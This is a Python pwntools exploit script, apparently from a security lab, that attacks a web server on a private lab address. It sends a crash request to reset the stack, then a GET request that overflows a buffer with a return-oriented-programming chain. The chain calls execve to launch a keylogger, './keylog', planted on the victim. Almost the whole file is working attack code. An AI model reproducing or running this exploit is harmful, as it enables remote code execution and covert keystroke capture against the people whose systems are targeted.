#!/usr/bin/env python3

from pwn import *
from time import sleep

server_addr = "10.0.2.15"
port = 8080

original_rbp = 0x7ffff760aa00
input_buffer_rbp_offset = 0x250 # The vulnerable buffer begins at rbp - 0x250
input_buffer_prefix_len = 49

message_prefix = b"GET /data.txt HTTP/1.1\r\n"

# Exactly 8 bytes. Copy the keylogger to the victim as ./keylog.
keylogger = b"./keylog"

from struct import pack

# Padding goes here
p = b''

p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403519) # pop rax ; ret
p += b'./keylog'
p += pack('<Q', 0x0000000000403514) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403527) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000403514) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000402801) # pop rdi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000402599) # pop rsi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403527) # xor rax, rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
# p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x0000000000403519) # pop rax ; ret
p += pack('<Q', 0x000000000000003b) # 59
p += pack('<Q', 0x000000000040354b) # syscall
    



# Build the payload
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix)
sc1_exploit = message_prefix
sc1_exploit += b"q" * padding_size
sc1_exploit += p
sc1_exploit += b"\r\n\r\n"

if b"\x00" in sc1_exploit:
    print("Payload contains NUL bytes")
    print("First NUL offset:", sc1_exploit.find(b"\x00"))

crash_payload = (message_prefix + b"q" * ( input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix))+ b"B" * 8+ b"\r\n\r\n")

### PERFORM THE ATTACK ###
r = remote(server_addr, port)
print(f"Sending crash")
r.send(crash_payload) # Send crash payload
#The crash is intended to reset the server's state so the next connection gets a predictable stack address.
# You can read the response using `r.recv()` or `r.recvall()`
r.close()

sleep(2)# Let the server restart

r = remote(server_addr, port)
print(f"Sending ROP payload of {len(sc1_exploit)} bytes")
r.send(sc1_exploit)# Send attack payload
try:
    print(r.recvall(timeout=5))
except EOFError:
    pass
r.close()